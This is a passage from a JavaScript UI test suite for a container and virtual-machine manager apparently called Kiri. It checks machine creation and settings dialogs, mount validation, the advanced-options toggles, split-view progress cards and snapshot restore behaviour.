  if (!document.querySelector("#n-cmd code").textContent.includes("--config /tmp/pinned.yaml") || !document.querySelector("#n-cmd code").textContent.includes("--storage 64g")) {
    throw new Error("blurring an empty/invalid disk entry must preserve storagePinned and --config");
  }
  // Typing the host disk maximum clears storagePinned consistently with the stepper.
  diskInp.value = "64";
  diskInp.dispatchEvent(new Event("input", { bubbles: true }));
  diskInp.dispatchEvent(new Event("blur", { bubbles: true }));
  if (document.querySelector("#n-cmd code").textContent.includes("--storage ")) {
    throw new Error("typing host disk max must clear pinned --storage");
  }
  document.getElementById("n-name").value = "cfg-box-3";
  document.getElementById("n-name").dispatchEvent(new Event("input", { bubbles: true }));
  document.getElementById("n-go").click();
  const createReq3 = sent.findLast((x) => x.cmd === "machinecreate");
  eq(createReq3?.value?.storagemb, null, "typing host disk max must submit storagemb=null");

  // 1b. Settings extra-mount validation uses m.drive (dev.kiri.machine.folder) even when home is a custom folder.
  kiri.on({
    type: "lists",
    containers: [
      ...ui.containers,
      {
        Id: "mc-drv",
        Names: ["/machine-drv"],
        Image: "ubuntu:24.04",
        State: "running",
        Status: "Up 1m",
        Ports: [],
        Labels: {
          "dev.kiri.machine": "drv",
          "dev.kiri.machine.distro": "ubuntu",
          "dev.kiri.machine.home": "/tmp/custom-home",
          "dev.kiri.machine.folder": "/Volumes/Work",
        },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  openMachine("drv", "settings");
  kiri.on({
    type: "inspect",
    id: "mc-drv",
    info: {
      Id: "mc-drv",
      Name: "/machine-drv",
      Config: { Labels: { "dev.kiri.machine": "drv", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "/tmp/custom-home", "dev.kiri.machine.folder": "/Volumes/Work" } },
      HostConfig: {},
      State: { Running: true },
    },
  });
  document.getElementById("ms-addmount").click();
  kiri.on({ type: "machinepicked", kind: "dir", path: "/tmp/Work", fat: false });
  eq(document.querySelector('[data-msmtgt="0"]')?.value, "/mnt/Work-2", "Settings addmount must deduplicate against m.drive (/mnt/Work)");
  const tgtInp = document.querySelector('[data-msmtgt="0"]');
  tgtInp.value = "/mnt/Work";
  tgtInp.dispatchEvent(new Event("input", { bubbles: true }));
  if (!document.getElementById("ms-save").disabled) throw new Error("Settings Save must disable when extra mount collides with m.drive");

  // 2. Post-create Settings: Alpine disables systemd toggle.
  openMachine("alp", "settings");
  kiri.on({
    type: "inspect",
    id: "mc2",
    info: {
      Id: "mc2",
      Name: "/machine-alp",
      Config: { Labels: { "dev.kiri.machine": "alp", "dev.kiri.machine.distro": "alpine", "dev.kiri.machine.home": "local" } },
      HostConfig: {},
      State: { Running: true },
    },
  });
  if (!document.getElementById("ms-sys")?.disabled) throw new Error("Alpine Settings must disable systemd toggle");

  // 3. Post-create Settings: adding a mount and toggling docker switches save note and locks during recreate-in-place.
  openMachine("dev", "settings");
  kiri.on({
    type: "inspect",
    id: "mc1",
    info: {
      Id: "mc1",
      Name: "/machine-dev",
      Config: {
        Labels: {
          "dev.kiri.machine": "dev",
          "dev.kiri.machine.distro": "ubuntu",
          "dev.kiri.machine.home": "local",
          "dev.kiri.machine.mounts": JSON.stringify([{ source: "/tmp/existing", target: "/existing", ro: true }]),
        },
      },
      HostConfig: {},
      State: { Running: true },
    },
  });
  if (!document.getElementById("ms-note").textContent.includes("without restarting")) {
    throw new Error("initial Settings note should indicate live update");
  }
  document.getElementById("ms-addmount").click();
  eq(sent.at(-1)?.cmd, "machinepickfolder", "Settings Add folder opens native folder picker");
  kiri.on({ type: "machinepicked", kind: "dir", path: "/tmp/extra", fat: false });
  const dockerBox = document.getElementById("ms-docker");
  dockerBox.checked = true;
  dockerBox.dispatchEvent(new Event("change", { bubbles: true }));
  if (!document.getElementById("ms-note").textContent.includes("Restarts this machine in place")) {
    throw new Error("structural edit must warn that machine restarts in place");
  }
  if (document.getElementById("ms-save").disabled) throw new Error("Save button must enable after structural edit");
  document.getElementById("ms-save").click();
  const updReq = sent.findLast((x) => x.cmd === "machineupdate");
  eq(updReq?.value?.docker, true, "machineupdate carries docker toggle");
  eq(updReq?.value?.mounts?.length, 2, "machineupdate carries updated mounts list");
  if (!mach.restoring.has("dev")) throw new Error("structural machineupdate must lock machine during recreate");
  if (document.querySelector('.dacts [data-m="delete"]')) throw new Error("Delete must stay hidden during structural machineupdate");

  // Completing structural update transitions openId and clears lock once lists delivers mc3.
  kiri.on({ type: "machineupdated", oldName: "dev", name: "dev", newId: "mc3" });
  if (!mach.restoring.has("dev")) throw new Error("lock must stay until lists delivers newId");
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "mc3",
        Names: ["/machine-dev"],
        Image: "kiri-machine-base/dev:update-1",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: {
          "dev.kiri.machine": "dev",
          "dev.kiri.machine.distro": "ubuntu",
          "dev.kiri.machine.home": "local",
          "dev.kiri.machine.docker": "1",
          "dev.kiri.machine.mounts": JSON.stringify([
            { source: "/tmp/existing", target: "/existing", ro: true },
            { source: "/tmp/extra", target: "/extra", ro: false },
          ]),
        },
      },
    ],
    images: [], volumes: [], networks: [],
  });
  if (mach.restoring.has("dev")) throw new Error("lock must clear once lists delivers mc3");
  eq(mach.openId, "mc3", "openId tracks replacement container after structural machineupdate");

  // 4. Host bridge toggle in Create dialog (off by default) and Settings triggers structural update.
  newMachine("ubuntu");
  if (document.getElementById("n-bridge")?.checked) throw new Error("Host bridge must default to OFF");
  if (document.querySelector("#n-cmd code").textContent.includes("--host-bridge")) {
    throw new Error("default CLI preview must not include --host-bridge");
  }
  document.getElementById("n-bridge").checked = true;
  document.getElementById("n-bridge").dispatchEvent(new Event("change", { bubbles: true }));
  if (!document.querySelector("#n-cmd code").textContent.includes("--host-bridge")) {
    throw new Error("toggling Host bridge on must add --host-bridge to CLI preview");
  }
  document.querySelector(".dialog.nm [data-x]")?.click();

  openMachine("dev", "settings");
  kiri.on({
    type: "inspect",
    id: "mc3",
    info: {
      Id: "mc3",
      Name: "/machine-dev",
      Config: { Labels: { "dev.kiri.machine": "dev", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local", "dev.kiri.machine.docker": "1" } },
      HostConfig: {},
      State: { Running: true },
    },
  });
  const bridgeBox = document.getElementById("ms-bridge");
  if (!bridgeBox || bridgeBox.checked) throw new Error("Settings Host bridge must default to unchecked");
  bridgeBox.checked = true;
  bridgeBox.dispatchEvent(new Event("change", { bubbles: true }));
  if (!document.getElementById("ms-note").textContent.includes("Restarts this machine in place")) {
    throw new Error("toggling Host bridge in Settings must warn that machine restarts in place");
  }
  document.getElementById("ms-save").click();
  const bridgeUpd = sent.findLast((x) => x.cmd === "machineupdate");
  eq(bridgeUpd?.value?.hostBridge, true, "machineupdate sends hostBridge: true");
});

t("new machine collapses opt-in switches into Advanced options and auto-expands on config import", () => {
  newMachine("ubuntu");
  const adv = document.getElementById("n-adv");
  if (!adv) throw new Error("Advanced options disclosure #n-adv must exist");
  if (adv.open) throw new Error("Advanced options must start collapsed by default");
  for (const id of ["n-sshagent", "n-bridge", "n-docker", "n-sys"]) {
    if (!adv.contains(document.getElementById(id))) {
      throw new Error(`#${id} must live inside #n-adv`);
    }
  }
  const intel = document.getElementById("n-intel");
  if (intel && !adv.contains(intel)) {
    throw new Error("#n-intel must live inside #n-adv when present");
  }
  eq(document.getElementById("n-adv-meta")?.textContent, "", "no count pill when all advanced switches are off");

  // Toggling switches updates the collapsed counter badge.
  document.getElementById("n-bridge").checked = true;
  document.getElementById("n-bridge").dispatchEvent(new Event("change", { bubbles: true }));
  eq(document.getElementById("n-adv-meta")?.textContent, "1 enabled", "1 enabled badge after enabling host bridge");
  document.getElementById("n-docker").checked = true;
  document.getElementById("n-docker").dispatchEvent(new Event("change", { bubbles: true }));
  eq(document.getElementById("n-adv-meta")?.textContent, "2 enabled", "2 enabled badge after enabling docker access");

  // Manual collapse stays collapsed during unrelated form edits.
  adv.open = false;
  const nameInput = document.getElementById("n-name");
  nameInput.value = "my-dev-box";
  nameInput.dispatchEvent(new Event("input", { bubbles: true }));
  if (adv.open) throw new Error("unrelated name edits must not reopen Advanced options");

  // Importing a YAML config with an advanced option enabled expands Advanced options.
  document.getElementById("n-importcfg").click();
  kiri.on({
    type: "machineconfigloaded",
    path: "/tmp/adv.yaml",
    fileName: "adv.yaml",
    config: { distro: "ubuntu", host_bridge: true },
  });
  if (!adv.open) throw new Error("importing config with host_bridge must expand Advanced options");
  eq(document.getElementById("n-adv-meta")?.textContent, "1 enabled", "config import count matches enabled advanced options");

  // Importing a plain YAML config collapses Advanced options again.
  document.getElementById("n-importcfg").click();
  kiri.on({
    type: "machineconfigloaded",
    path: "/tmp/plain.yaml",
    fileName: "plain.yaml",
    config: { distro: "debian" },
  });
  if (adv.open) throw new Error("importing plain config with no advanced switches must collapse Advanced options");
  eq(document.getElementById("n-adv-meta")?.textContent, "", "plain config clears advanced count pill");
  document.querySelector(".dialog.nm [data-x]")?.click();
});

t("machine internal images stay out of Images tab and creating/starting updates split view live", () => {
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "mr1",
        Names: ["/machine-rocky"],
        Image: "kiri-machine-distro/rockylinux:9",
        ImageID: "sha256:rocky9",
        State: "running",
        Status: "Up 1m",
        Ports: [],
        Labels: { "dev.kiri.machine": "rocky", "dev.kiri.machine.distro": "rocky", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [
      { Id: "sha256:rocky9", RepoTags: ["kiri-machine-distro/rockylinux:9"], Size: 67500000 },
      { Id: "sha256:snap1", RepoTags: ["kiri-machine-snap/rocky:v1"], Size: 68000000, Labels: { "dev.kiri.machine.snapshot": "v1" } },
      { Id: "sha256:base1", RepoTags: ["kiri-machine-base/rocky:upd1"], Size: 68000000 },
      { Id: "sha256:shared1", RepoTags: ["ubuntu:24.04", "kiri-machine-distro/ubuntu:24.04"], Size: 30000000 },
    ],
    volumes: [],
    networks: [],
  });
  eq(ui.images.length, 1, "only user-tagged images appear in Images tab");
  eq(JSON.stringify(ui.images[0].RepoTags), JSON.stringify(["ubuntu:24.04"]), "internal kiri-machine-distro tag is stripped from shared user image");

  // New Machine dialog still recognizes cached kiri-machine-distro/rockylinux:9 as Already downloaded.
  show("machines");
  newMachine("rocky");
  eq(document.getElementById("n-size")?.textContent, "Already downloaded", "cached machine distro shows Already downloaded");
  document.querySelector(".dialog.nm [data-x]")?.click();

  // Machine Overview shows clean display image name without kiri-machine-distro/ prefix.
  const rocky = mFind("rocky");
  eq(rocky?.image, "rockylinux:9", "machine display image strips kiri-machine-distro prefix");

  // In Split view, creating a machine auto-selects it in the right pane and streams live progress.
  const prevLayout = prefs.listLayout;
  prefs.listLayout = "split";
  machClose();
  show("machines");
  newMachine("ubuntu");
  const nameInp = document.getElementById("n-name");
  nameInp.value = "live-box";
  nameInp.dispatchEvent(new Event("input", { bubbles: true }));
  document.getElementById("n-go").click();
  eq(mach.open, "live-box", "creating a machine in Split view immediately selects it in the detail pane");
  const prog1 = document.querySelector("#dr-pane .mprog-card");
  if (!prog1) throw new Error("Split view right pane must show live progress card while creating");
  kiri.on({ type: "machineprogress", name: "live-box", busy: "Downloading 42%", pull: 42 });
  if (!document.querySelector("#dr-pane .mprog-card")?.textContent.includes("Downloading 42%")) {
    throw new Error("machineprogress must update the Split view progress card live");
  }
  kiri.on({ type: "machineprogress", name: "live-box", busy: "Setting up…", pull: null });
  if (!document.querySelector("#dr-pane .mprog-card")?.textContent.includes("Setting up")) {
    throw new Error("Setting up phase must update the Split view progress card");
  }
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "mlive",
        Names: ["/machine-live-box"],
        Image: "kiri-machine-distro/ubuntu:24.04",
        ImageID: "sha256:shared1",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: { "dev.kiri.machine": "live-box", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [{ Id: "sha256:shared1", RepoTags: ["ubuntu:24.04", "kiri-machine-distro/ubuntu:24.04"], Size: 30000000 }],
    volumes: [],
    networks: [],
  });
  kiri.on({ type: "machineready", name: "live-box" });
  if (document.querySelector("#dr-pane .mprog-card")) {
    throw new Error("progress card must disappear once machine is ready");
  }
  eq(mach.open, "live-box", "Split view stays on live-box after it becomes ready");

  // confirmRemove must not stack duplicate alert dialogs.
  confirmRemove("Remove first?", "", "Remove", () => {});
  confirmRemove("Remove second?", "", "Remove", () => {});
  eq(document.querySelectorAll(".scrim[data-confirm-remove]").length, 1, "confirmRemove replaces prior confirm instead of stacking");
  document.querySelector(".scrim[data-confirm-remove] [data-close]")?.click();

  // Normal machines hide empty Logs tab; systemd machines show it.
  if (document.querySelector('#dr-pane [data-tab="logs"]')) {
    throw new Error("Logs tab must be hidden by default on non-systemd machines");
  }

  // Restoring a snapshot while in Split view must stay in Split view across both
  // machinesnapshots and the real mach.restoring lists rebind path.
  openMachine("live-box", "snapshots", { drawer: true });
  eq(ui.drawer.full, false, "openMachine in split view stays in drawer");
  mach.restoring.set("live-box", { snap: "v1", oldId: "mlive" });
  kiri.on({
    type: "machinesnapshots",
    name: "live-box",
    action: "restore",
    snap: "v1",
    newId: "mlive2",
    snapshots: [{ name: "v1", created: 1700000000, size: 100000 }],
  });
  eq(ui.drawer.full, false, "snapshot restore must preserve Split view instead of switching to full page");
  kiri.on({
    type: "lists",
    containers: [
      {
        Id: "mlive2",
        Names: ["/machine-live-box"],
        Image: "kiri-machine-base/live-box:restore-14bfa-18f65882eb914210-3",
        ImageID: "sha256:restored1",
        State: "running",
        Status: "Up 1s",
        Ports: [],
        Labels: { "dev.kiri.machine": "live-box", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local", "dev.kiri.machine.systemd": "1" },
      },
      {
        Id: "mstopped",
        Names: ["/machine-stopped-box"],
        Image: "kiri-machine-distro/native/r/ubuntu:24.04",
        ImageID: "sha256:shared1",
        State: "exited",
        Status: "Exited (0)",
        Ports: [],
        Labels: { "dev.kiri.machine": "stopped-box", "dev.kiri.machine.distro": "ubuntu", "dev.kiri.machine.home": "local" },
      },
    ],
    images: [],
    volumes: [],
    networks: [],
  });
  eq(ui.drawer.full, false, "lists delivery after snapshot restore keeps Split view even when mach.restoring rebinds");
  eq(mFind("live-box")?.image, "Ubuntu (restored)", "kiri-machine-base restore tag displays cleanly");
  if (!document.querySelector('#dr-pane [data-tab="logs"]')) {
    throw new Error("Logs tab must show when Background services (systemd) is enabled");
  }

  // Starting a stopped machine in Split view selects it even when another machine is open and shows progress card.
  mAct("start", mFind("stopped-box"));
  eq(mach.open, "stopped-box", "starting a stopped machine in Split view selects it even when another machine is open");
  if (!document.querySelector("#dr-pane .mprog-card")?.textContent.includes("Starting")) {
    throw new Error("starting a stopped machine in Split view must show Starting progress card");
  }
  kiri.on({ type: "startfailed", id: "mstopped", error: "test start fail" });
  eq(ui.starting.has("mstopped"), false, "startfailed must clear ui.starting");
  delete ui.startErr["mstopped"];
  openMachine("live-box", "snapshots", { drawer: true });

  // Snapshot row actions use icon buttons (ibtn) backed by confirmation modals.
  const snapRestoreBtn = document.querySelector('#dr-pane [data-m="snaprestore"][data-snap="v1"]');
  const snapDeleteBtn = document.querySelector('#dr-pane [data-m="snapdelete"][data-snap="v1"]');
  if (!snapRestoreBtn?.classList.contains("ic") || !snapRestoreBtn.querySelector("svg")) {
    throw new Error("snapshot restore action must be an icon button");
  }
  if (!snapDeleteBtn?.classList.contains("ic") || !snapDeleteBtn.querySelector("svg")) {
    throw new Error("snapshot delete action must be an icon button");
  }
  snapDeleteBtn.click();
  if (!document.querySelector(".scrim[data-confirm-remove] h3")?.textContent.includes("Delete snapshot v1")) {
    throw new Error("clicking snapshot delete icon must open confirmation modal");
  }
  document.querySelector(".scrim[data-confirm-remove] [data-close]")?.click();

  // Settings -> Appearance -> Sidebar -> Kubernetes toggle stays in sync with sidebar visibility.
  const prevSideK8s = prefs.sideK8s;
  prefs.sideK8s = false;
  k8sSide();
  show("settings");
  prefs.tab = "appearance";
  render();
  const k8sSw1 = document.querySelector('[data-ap-side="k8s"]');
  eq(k8sSw1?.getAttribute("aria-checked"), "false", "Kubernetes sidebar toggle starts off when hidden");
  k8sSw1.click();
  eq(document.querySelector('[data-ap-side="k8s"]')?.getAttribute("aria-checked"), "true", "Kubernetes sidebar toggle reflects ON immediately after click");
  eq($("k8s-nav")?.hidden, false, "Kubernetes sidebar nav is visible after toggling ON");
  document.querySelector('[data-ap-side="k8s"]').click();
  eq(document.querySelector('[data-ap-side="k8s"]')?.getAttribute("aria-checked"), "false", "Kubernetes sidebar toggle reflects OFF immediately after second click");
  eq($("k8s-nav")?.hidden, true, "Kubernetes sidebar nav is hidden after toggling OFF");
  prefs.sideK8s = prevSideK8s;
  k8sSide();

  // Collision-free JS cache ref and lossless display round-trip.
  const jsPort = mDistroCacheRef("reg.example:5000/app:1", "");
  const jsDash = mDistroCacheRef("reg.example-5000/app:1", "");
  if (jsPort === jsDash) throw new Error("JS cache refs must not collide on registry port vs dash");
  eq(mDisplayImage(jsPort), "reg.example:5000/app:1", "mDisplayImage restores registry port cleanly");
  eq(mDisplayImage(jsDash), "reg.example-5000/app:1", "mDisplayImage restores dashed host cleanly");
  if (mDistroCacheRef("arch-amd64/ubuntu:1", "") === mDistroCacheRef("ubuntu:1", "amd64")) {
    throw new Error("JS cache refs must not collide on arch-amd64/ repo vs amd64 arch");
  }

  // New Machine Home folder uses segmented control (with arrow-key navigation) + live path mapping card.
  kiri.on({ type: "machineinfo", diskPath: "/Users/ada/Library/Application Support/Kiri/vm/data.img" });
  show("machines");
  newMachine("ubuntu");
  const segLocal = document.querySelector('[data-home="local"]');
  if (!segLocal) throw new Error("Home folder segmented control must exist");
  segLocal.click();
  eq(segLocal.getAttribute("aria-checked"), "true", "clicking Isolated selects local home");
  segLocal.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowRight", bubbles: true }));
  eq(document.querySelector('[data-home="folder"]')?.getAttribute("aria-checked"), "true", "ArrowRight moves Home folder radio to Folder");
  document.querySelector('[data-home="folder"]').dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowLeft", bubbles: true }));
  eq(segLocal.getAttribute("aria-checked"), "true", "ArrowLeft moves Home folder radio back to Isolated");
  if (!document.getElementById("p-dir")?.textContent.includes(mach.info.ownHome)) {
    throw new Error("Isolated home path card must display exact guest home path");
  }
  if (!document.getElementById("n-hnote")?.textContent.includes("/Users/ada/Library/Application Support/Kiri/vm/data.img")) {
    throw new Error("Isolated home path card must display full host disk path");
  }
  if (!WIN) {
    document.querySelector('[data-home="host"]').click();
    if (!document.getElementById("p-dir")?.textContent.includes(mach.info.hostHome)) {
      throw new Error("Host home path card must display exact host home path");
    }
    if (!document.getElementById("n-hmap")?.classList.contains("live")) {
      throw new Error("Host home path card must carry green live-mount styling");
    }
  }
  document.querySelector(".dialog.nm [data-x]")?.click();

  // Split view & Detail header show live Stopping… / rolling state immediately when Stop/Remove is clicked,
  // and busy pill omits data-live so the 1-second ticker never overwrites it.
  kiri.on({
    type: "lists",
    containers: [
      { Id: "cstop1", Names: ["/slow-bash"], Image: "ubuntu:24.04", ImageID: "sha256:shared1", State: "running", Status: "Up 1m", Ports: [], Labels: {} },
    ],
    images: [], volumes: [], networks: [],
  });
  show("containers");
  openDetail("cstop1", { drawer: true });
  ctrActing("stop", "cstop1");
  if (!document.querySelector('#dr-pane [data-c="stop"].rolling')) {
    throw new Error("Detail header Stop button must roll while stopping");
  }
  if (!document.querySelector('.sp-list [data-c="stop"].rolling')) {
    throw new Error("Split view list Stop button must roll while stopping");
  }
  const busyPill = document.querySelector("#dr-pane .pill.busy");
  if (!busyPill?.textContent.includes("Stopping")) {
    throw new Error("Detail header status pill must show Stopping… while stopping");
  }
  if (busyPill.hasAttribute("data-live")) {
    throw new Error("busy status pill must not have data-live attribute so 1s ticker cannot overwrite Stopping…");
  }
  ui.acting.delete("cstop1");

  // ui.starting clears in Split view as soon as lists reports container running.
  kiri.on({
    type: "lists",
    containers: [
      { Id: "cstop1", Names: ["/slow-bash"], Image: "ubuntu:24.04", ImageID: "sha256:shared1", State: "exited", Status: "Exited (0)", Ports: [], Labels: {} },
    ],
    images: [], volumes: [], networks: [],
  });
  containerAction("start", "cstop1");
  eq(ui.starting.has("cstop1"), true, "containerAction start tracks cstop1 in ui.starting");
  kiri.on({
    type: "lists",
    containers: [
      { Id: "cstop1", Names: ["/slow-bash"], Image: "ubuntu:24.04", ImageID: "sha256:shared1", State: "running", Status: "Up 1s", Ports: [], Labels: {} },
    ],
    images: [], volumes: [], networks: [],
  });
  eq(ui.starting.has("cstop1"), false, "ctrActed clears ui.starting in Split view when container becomes running");

  prefs.listLayout = prevLayout;
});

report(R);
